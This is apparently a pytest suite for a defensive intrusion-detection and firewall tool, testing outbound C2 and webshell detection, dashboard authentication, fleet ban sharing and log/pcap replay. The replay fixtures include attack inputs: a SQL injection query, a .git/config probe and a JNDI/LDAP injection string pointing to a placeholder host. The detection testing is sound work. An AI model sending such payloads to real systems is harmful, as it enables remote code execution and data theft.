"""Outbound monitor, dashboard, fleet, replay, feedback commands."""
import json
import os
import struct
import time
import urllib.error
import urllib.request

import pytest

from port_authority.auth import Identity
from port_authority.bus import EventBus
from port_authority.config import Config, DashboardConfig, FleetConfig, OutboundConfig
from port_authority.dashboard import Dashboard
from port_authority.engine.pipeline import Pipeline
from port_authority.fleet import FleetNode, sign
from port_authority.lists import ListManager
from port_authority.replay import replay
from port_authority.sensors.outbound import OutboundMonitor, _decode_proc_addr
from port_authority.sensors.packet import Packet
from port_authority.store import EventStore

from .test_sensors import ipv4_tcp


# ---------------------------------------------------------------- outbound
class FakeResolver:
    def __init__(self, uid):
        self.uid = uid

    def uid_only(self, proto, ip, port):
        return self.uid

    def describe(self, proto, ip, port):
        return {"uid": self.uid, "user": "www-data", "pid": 4242, "comm": "sh", "exe": "/usr/bin/dash"}


class FakeIntel:
    def lookup(self, ip, direction="both"):
        return "feodo_c2" if ip == "45.9.148.3" else None


class FakeFirewall:
    def __init__(self):
        self.added = []

    def add_timeout_element(self, prefix, ip, ttl):
        self.added.append((prefix, ip, ttl))


def outbound_env(mode="monitor", global_mode="enforce", uid=33):
    cfg = Config()
    cfg.engine.custom_rules_dir = ""
    cfg.general.mode = global_mode
    cfg.outbound = OutboundConfig(enabled=True, mode=mode, fanout_limit=5)
    lists = ListManager()
    bus = EventBus()
    alerts = []
    bus.subscribe("alert", lambda t, p: alerts.append(p))
    store = EventStore(":memory:", bus=bus)
    pipeline = Pipeline.build(cfg, lists, store=store, bus=bus)
    mon = OutboundMonitor(cfg.outbound, pipeline, FakeIntel(), FakeFirewall(), FakeResolver(uid))
    mon._service_uids = {33}
    return mon, store, alerts, lists


def syn(dst, dport, sport=40000):
    return Packet(4, "192.0.2.10", dst, "tcp", sport, dport, 0x02, b"")


def test_outbound_c2_monitor_vs_block():
    mon, store, alerts, lists = outbound_env("monitor")
    assert mon.handle(syn("45.9.148.3", 443)) == "accept"
    ev = store.list_events()[0]
    assert ev["direction"] == "out" and ev["dst_ip"] == "45.9.148.3" and "sh[4242] user=www-data" in ev["process"]
    assert alerts[-1]["kind"] == "outbound" and not lists.bans()  # never bans our own address
    mon, store, alerts, lists = outbound_env("block")
    assert mon.handle(syn("45.9.148.3", 443)) == "drop"
    assert mon.firewall.added == [("outblock", "45.9.148.3", 86400)]


def test_outbound_block_needs_global_enforce():
    mon, *_ = outbound_env("block", global_mode="monitor")
    assert mon.handle(syn("45.9.148.3", 443)) == "accept"


def test_webshell_heuristic_and_backdoor_port():
    mon, store, *_ = outbound_env(uid=33)
    mon.handle(syn("198.51.100.20", 4444))
    ev = store.list_events()[0]
    assert ev["score"] == 75 and any("webshell" in r for r in ev["reasons"]) and any("4444" in r for r in ev["reasons"])
    mon2, store2, *_ = outbound_env(uid=1000)
    assert mon2.handle(syn("198.51.100.21", 443)) == "accept" and store2.list_events() == []


def test_outbound_fanout_and_non_syn_ignored():
    mon, store, *_ = outbound_env(uid=1000)
    for i in range(6):
        mon.handle(syn(f"198.51.100.{i}", 443), now=1000.0 + i)
    assert any("different hosts" in r for r in store.list_events()[0]["reasons"])
    assert mon.handle(Packet(4, "192.0.2.10", "45.9.148.3", "tcp", 1, 443, 0x10, b"x")) == "accept"


def test_proc_address_decoding():
    assert _decode_proc_addr("0100007F:1F90") == ("127.0.0.1", 8080)
    assert _decode_proc_addr("00000000000000000000000001000000:0016") == ("::1", 22)


# ---------------------------------------------------------------- dashboard
@pytest.fixture
def dash():
    calls = []

    def dispatcher(identity, cmd, args):
        calls.append((identity, cmd, args))
        if cmd == "status":
            return {"ok": True, "result": {"mode": "monitor"}}
        return {"ok": True, "result": {"cmd": cmd, "role": identity.role}}

    d = Dashboard(DashboardConfig(enabled=True, listen="127.0.0.1:0"), dispatcher)
    d.start()
    yield d, calls
    d.stop()


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def _open(url, data=None, headers=None, method=None):
    opener = urllib.request.build_opener(NoRedirect)
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        resp = opener.open(req, timeout=5)
        return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read()


def test_dashboard_login_flow_and_roles(dash):
    d, calls = dash
    base = f"http://127.0.0.1:{d.port}"
    status, headers, body = _open(base + "/")
    assert status == 200 and b"port.authority" in body and "default-src 'none'" in headers["Content-Security-Policy"]
    assert _open(base + "/api/status")[0] == 401
    viewer = Identity(uid=1001, user="bob", role="viewer", is_root=False)
    url = d.login_url(viewer)
    status, headers, _ = _open(url.replace("127.0.0.1:0", f"127.0.0.1:{d.port}"))
    assert status == 302
    cookie = headers["Set-Cookie"].split(";")[0]
    assert "HttpOnly" in headers["Set-Cookie"] and "SameSite=Strict" in headers["Set-Cookie"]
    assert _open(url)[0] == 403  # single use
    status, _, body = _open(base + "/api/session", headers={"Cookie": cookie})
    session = json.loads(body)["result"]
    assert session["role"] == "viewer" and session["user"] == "web:bob"
    assert json.loads(_open(base + "/api/status", headers={"Cookie": cookie})[2])["result"]["mode"] == "monitor"
    assert calls[-1][0].uid == -1 and not calls[-1][0].is_root  # web identities are never root
    # POST without CSRF token is rejected before reaching the dispatcher
    n = len(calls)
    status, _, _ = _open(base + "/api/ban.add", data=b'{"ip":"1.2.3.4"}', headers={"Cookie": cookie}, method="POST")
    assert status == 403 and len(calls) == n
    status, _, body = _open(base + "/api/ban.add", data=b'{"ip":"1.2.3.4"}', method="POST",
                            headers={"Cookie": cookie, "X-CSRF-Token": session["csrf"],
                                     "Content-Type": "application/json"})
    assert status == 200 and calls[-1][1] == "ban.add"  # RBAC is enforced by the dispatcher
    # root-only and unknown commands are not exposed
    assert _open(base + "/api/secret.set", data=b"{}", method="POST",
                 headers={"Cookie": cookie, "X-CSRF-Token": session["csrf"]})[0] == 404
    assert _open(base + "/api/firewall.teardown", headers={"Cookie": cookie})[0] == 404


def test_dashboard_rejects_disallowed_clients():
    d = Dashboard(DashboardConfig(enabled=True, listen="127.0.0.1:0", allow=["192.0.2.0/24"]), lambda *a: {})
    d.start()
    try:
        assert _open(f"http://127.0.0.1:{d.port}/")[0] == 403
    finally:
        d.stop()


# ---------------------------------------------------------------- fleet
KEY = "a" * 64


def fleet_node(name, peers=(), accept=True):
    lists = ListManager(never_ban=["10.0.0.0/8"])
    cfg = FleetConfig(enabled=True, node_name=name, listen="127.0.0.1:0", peers=list(peers),
                      allowed_sources=["127.0.0.0/8"], accept_bans=accept, sync_interval="1h")
    node = FleetNode(cfg, lambda: KEY, lists)
    lists.listeners.append(node.on_list_change)
    return node, lists


def test_fleet_shares_bans_end_to_end():
    b, b_lists = fleet_node("web-2")
    b.start_server()
    a, a_lists = fleet_node("web-1", peers=[f"http://127.0.0.1:{b.port}"])
    try:
        a_lists.ban("203.0.113.66", ttl=3600, reason="sqli")
        a_lists.ban("10.1.1.1", ttl=3600, reason="x", force=True)  # B's never_ban protects it
        res = a.push(a.local_bans())
        assert res == {f"http://127.0.0.1:{b.port}": "ok"}
        assert b_lists.is_banned("203.0.113.66") and not b_lists.is_banned("10.1.1.1")
        ban = b_lists.bans()[0]
        assert ban.added_by == "fleet:web-1" and ban.reason.startswith("fleet:web-1: sqli")
        # received bans are not re-shared
        assert b.local_bans() == []
        # sync pulls the peer's own bans
        b_lists.ban("198.51.100.99", ttl=3600, reason="honeypot")
        assert a.sync()[f"http://127.0.0.1:{b.port}"] == "1 bans applied"
        assert a_lists.is_banned("198.51.100.99")
    finally:
        b.stop()


def test_fleet_rejects_bad_signature_replay_and_strangers():
    node, _ = fleet_node("web-2")
    body = b'{"node":"x","bans":[]}'
    ts = str(int(time.time()))
    good = {"x-pa-timestamp": ts, "x-pa-signature": sign(KEY.encode(), "POST", "/fleet/v1/bans", ts, body)}
    assert node.verify("127.0.0.1", "POST", "/fleet/v1/bans", good, body) == (True, "")
    assert node.verify("127.0.0.1", "POST", "/fleet/v1/bans", good, body)[1] == "replayed request"
    bad = {**good, "x-pa-signature": sign(b"b" * 64, "POST", "/fleet/v1/bans", ts, body)}
    assert "bad signature" in node.verify("127.0.0.1", "POST", "/fleet/v1/bans", bad, body)[1]
    assert "allowed_sources" in node.verify("203.0.113.1", "POST", "/fleet/v1/bans", good, body)[1]
    old = str(int(time.time()) - 3600)
    stale = {"x-pa-timestamp": old, "x-pa-signature": sign(KEY.encode(), "POST", "/fleet/v1/bans", old, body)}
    assert "stale" in node.verify("127.0.0.1", "POST", "/fleet/v1/bans", stale, body)[1]


def test_fleet_caps_duration_and_rate():
    node, lists = fleet_node("web-2")
    node.cfg.max_bans_per_minute = 2
    applied = node.apply_remote("web-1", [{"ip": f"203.0.113.{i}", "ttl": 10 ** 9} for i in range(5)])
    assert applied == 2 and node.stats["rejected"] == 3
    assert lists.bans()[0].remaining() <= 7 * 86400


# ---------------------------------------------------------------- replay
def test_replay_combined_log(tmp_path):
    log = tmp_path / "access.log"
    log.write_text(
        '198.51.100.1 - - [10/Dec/2026:10:00:00 +0800] "GET / HTTP/1.1" 200 10 "-" "Mozilla/5.0"\n'
        '203.0.113.9 - - [10/Dec/2026:10:00:01 +0800] "GET /p?id=1%27%20UNION%20SELECT%201-- HTTP/1.1" 200 1 "-" "x"\n'
        '203.0.113.10 - - [10/Dec/2026:10:00:02 +0800] "GET /.git/config HTTP/1.1" 404 1 "-" "x"\n'
        "garbage line\n")
    cfg = Config()
    report = replay(cfg, str(log))
    assert report["format"] == "combined" and report["counts"]["unparsed"] == 1
    assert [s["ip"] for s in report["would_ban_sources"]] == ["203.0.113.9"]
    assert report["review_band"][0]["src_ip"] == "203.0.113.10"


def test_replay_sees_attacks_older_than_the_newest_1000_events(tmp_path):
    # Regression: replay read events through list_events(), which the control API caps at 1000 rows, so an
    # attacker early in a long log vanished from the report once 1000 later events had been recorded.
    log = tmp_path / "access.log"
    lines = ['203.0.113.9 - - [10/Dec/2026:10:00:00 +0800] "GET /p?id=1%27%20UNION%20SELECT%201-- HTTP/1.1" 200 1 "-" "x"\n']
    lines += [f'198.51.100.{i % 250 + 1} - - [10/Dec/2026:10:{i // 60 % 60:02d}:{i % 60:02d} +0800] '
              f'"GET /.git/config HTTP/1.1" 404 1 "-" "x"\n' for i in range(1500)]
    log.write_text("".join(lines))
    report = replay(Config(), str(log))
    assert report["events"] > 1000
    assert "203.0.113.9" in [s["ip"] for s in report["would_ban_sources"]]


def test_replay_authlog(tmp_path):
    log = tmp_path / "auth.log"
    log.write_text("".join(f"Dec 10 12:00:0{i} web sshd[1]: Failed password for root from 203.0.113.50 port {i} ssh2\n"
                           for i in range(6)))
    report = replay(Config(), str(log))
    assert report["format"] == "authlog" and report["would_ban_sources"][0]["ip"] == "203.0.113.50"


def test_replay_pcap(tmp_path):
    frames = [
        ipv4_tcp("203.0.113.77", "192.0.2.1", 50000, 80, flags=0x02),  # SYN
        ipv4_tcp("192.0.2.1", "203.0.113.77", 80, 50000, flags=0x12),  # SYN/ACK (server side: ignored)
        ipv4_tcp("203.0.113.77", "192.0.2.1", 50000, 80, b"GET /?q=${jndi:ldap://x.example/a} HTTP/1.1\r\n\r\n"),
    ]
    data = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    for i, ip_pkt in enumerate(frames):
        eth = b"\x00" * 12 + b"\x08\x00" + ip_pkt
        data += struct.pack("<IIII", 1765340000 + i, 0, len(eth), len(eth)) + eth
    path = tmp_path / "cap.pcap"
    path.write_bytes(data)
    report = replay(Config(), str(path), mode="enforce")
    assert report["format"] == "pcap" and report["counts"]["evaluated"] == 2
    assert report["would_ban_sources"][0]["ip"] == "203.0.113.77"


def test_replay_rejects_pcapng(tmp_path):
    p = tmp_path / "x.pcapng"
    p.write_bytes(b"\x0a\x0d\x0d\x0a" + b"\x00" * 20)
    with pytest.raises(ValueError, match="pcapng"):
        replay(Config(), str(p))


# ---------------------------------------------------------------- daemon: feedback + misc commands
def test_daemon_feedback_and_commands(tmp_path):
    from port_authority.daemon import Daemon

    from .conftest import FakeRunner
    cfg = tmp_path / "config.toml"
    cfg.write_text(f'[general]\nstate_dir = "{tmp_path / "s"}"\nmode = "enforce"\n[engine]\ncustom_rules_dir = ""\n')
    users = {0: ("root", []), 1000: ("alice", ["port-authority-admin"])}
    d = Daemon(str(cfg), str(tmp_path / "secrets.toml"), socket_path=str(tmp_path / "s.sock"), runner=FakeRunner(),
               require_root=False, enable_sensors=False, enable_network=False, group_lookup=lambda u, g: users[u])
    d.setup()
    try:
        alice = d.authorizer.identify(1000, 1000)
        root = d.authorizer.identify(0, 0)
        from port_authority.engine.pipeline import Observation
        dec = d.pipeline.evaluate(Observation(sensor="weblog", src_ip="198.51.100.5", dst_port=443,
                                              text="GET /reports?q=select * from information_schema.tables HTTP/1.1"))
        assert dec.event_id
        res = d.dispatch(alice, "events.mark", {"id": dec.event_id, "label": "fp", "suppress": True})
        assert res["ok"] and any("suppressed PA-1005" in x for x in res["result"]["done"])
        again = d.pipeline.analyze_content(text="GET /reports?q=select * from information_schema.tables HTTP/1.1")
        assert "PA-1005" in again.suppressed
        assert d.dispatch(alice, "feedback.status", {})["result"]["samples"]["benign"] == 1
        # secrets: root only
        assert not d.dispatch(alice, "secret.set", {"table": "alert_secrets", "name": "slack", "value": "https://x"})["ok"]
        assert d.dispatch(root, "secret.set", {"table": "alert_secrets", "name": "slack", "value": "https://x/y"})["ok"]
        assert d.dispatch(alice, "secret.list", {})["result"]["alert_secrets"]["slack"] == "****"
        assert "https://x/y" not in json.dumps(d.store.list_audit())
        check = d.dispatch(alice, "intel.check", {"ip": "198.51.100.5"})["result"]
        assert check["offenses"] == 0 and check["banned"] is False
        dg = d.dispatch(alice, "digest.run", {})["result"]
        assert dg["source"] == "template" and os.path.exists(dg["path"])
        assert d.dispatch(alice, "status", {})["result"]["engine"]["suppressions"] == 1
        assert "pa_up 1" in d.metrics.render()
    finally:
        d.shutdown()


def test_fleet_ignores_bans_with_numbers_that_are_not_numbers():
    node, lists = fleet_node("web-9")
    applied = node.apply_remote("web-2", [
        {"ip": "203.0.113.5", "ttl": float("inf")}, {"ip": "203.0.113.6", "ttl": "soon"}, {"ip": "203.0.113.7", "score": "high"},
        {"ip": "203.0.113.8", "score": float("nan")}, None, 7, "x", {"ip": "203.0.113.9", "ttl": 600, "score": 10 ** 30}])
    assert applied == 1 and lists.is_banned("203.0.113.9") and not lists.is_banned("203.0.113.5")
    assert lists.bans()[0].score == 100 and node.stats["rejected"] == 7


def test_fleet_shares_the_address_seen_so_each_node_bans_by_its_own_prefix_setting():
    """A ban on an IPv6 /64 used to travel as the prefix's first address. A node that bans single addresses
    then banned "2001:db8:1:2::", which is nobody."""
    b, b_lists = fleet_node("web-2")                      # bans single addresses (the list manager's default)
    c, c_lists = fleet_node("web-3")
    c_lists.ipv6_ban_prefix = 64
    a, a_lists = fleet_node("web-1")
    a_lists.ipv6_ban_prefix = 64
    a_lists.ban("2001:db8:1:2::bad", ttl=3600, reason="sqli")
    shared = a.local_bans()
    assert shared == [{"ip": "2001:db8:1:2::bad", "prefix": 64, "ttl": shared[0]["ttl"], "reason": "sqli", "score": 0}]
    assert b.apply_remote("web-1", shared) == 1 and c.apply_remote("web-1", shared) == 1
    assert [x.key for x in b_lists.bans()] == ["2001:db8:1:2::bad"]
    assert [x.key for x in c_lists.bans()] == ["2001:db8:1:2::/64"] and c_lists.is_banned("2001:db8:1:2::1")
